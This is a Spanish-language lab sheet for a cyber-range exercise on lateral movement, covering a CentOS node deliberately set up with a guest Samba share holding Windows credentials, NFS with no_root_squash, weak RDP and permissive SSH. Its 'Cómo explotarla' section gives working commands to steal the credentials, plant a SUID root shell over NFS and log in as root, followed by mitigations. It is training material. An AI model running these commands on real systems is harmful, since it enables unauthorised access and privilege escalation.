# Vulnerabilidad 6 — Movimiento Lateral

**Nodo:** linux-target (CentOS 7)  ·  **Responsable:** Martha Denisse Lara Xocuis  ·  **Tipo:** Movimiento lateral  ·  **CWE-522** (credenciales mal protegidas), **CWE-732** (permisos indebidos)

## Qué es
Ocurre cuando un atacante, tras lograr un acceso inicial, explota fallas en servicios internos, protocolos o configuraciones mal hechas para saltar de un host a otro dentro de la red. Implementaciones mal configuradas de SMB, NFS, RDP o SSH abren esas rutas.

En este caso, este nodo expone varios servicios mal configurados a propósito:
- Samba (bakcup) accesible como invitado **sin contraseña**, con un archivo que contiene las credenciales del nodo Windows.
- NFS exportado a cualquier IP, con escritura y no_root_squash.
- RDP abierto en el puerto 3389, que junto con una cuenta débil da acceso gráfico remoto.
- SSH mal configurado con PermitRootLogin yPermitEmptyPasswords.

## Cómo se despliega
- Se sube con `copy_content`:
  - `setup.sh` → a `/root`
- `execute_program` corre `setup.sh`, que la deja lista.

## Bloque para el `cyber_range.yml` (nodo linux-target)
```yaml
- copy_content:
  - src: /home/TU_USUARIO/Automated-Cyberrange-Cyris/vulns/linux/06_mov_lateral_smb/setup.sh
    dst: /root
- execute_program:
  - program: /root/setup.sh
    interpreter: bash
```

## Cómo explotarla
**Samba, pivote a Windows (movimiento lateral):**
```bash
smbclient -L //<IP_LINUX>/ -N                                  # listar shares sin credenciales
smbclient //<IP_LINUX>/backup -N -c 'get credenciales_windows.txt'
cat credenciales_windows.txt        # soporte / 123456 (del Windows)
# luego usar esas credenciales contra el Windows (RDP/SMB)
```

**NFS → escalada a root (`no_root_squash`):**
```bash
showmount -e <IP_LINUX>                                        # ver lo exportado
mkdir -p /mnt/nfs && mount -t nfs <IP_LINUX>:/srv/nfs_compartido /mnt/nfs
cp /bin/bash /mnt/nfs/rootbash && chmod 4755 /mnt/nfs/rootbash # root local + no_root_squash
# en el servidor, como usuario normal:
/srv/nfs_compartido/rootbash -p        # shell root
```
 
**RDP / SSH → acceso remoto con credenciales débiles:**
```bash
xfreerdp /u:soporte /p:123456 /v:<IP_LINUX>     # acceso gráfico por RDP
ssh root@<IP_LINUX>                              # SSH permite root / contraseñas vacías
```



## Mitigación
Quitar `guest ok` y exigir autenticación en Samba; en NFS usar `root_squash`, `ro` y limitar por red
(no exportar a `*`); no guardar credenciales en texto plano; en SSH deshabilitar `PermitRootLogin` y
`PermitEmptyPasswords`; cerrar puertos innecesarios y **segmentar la red**.
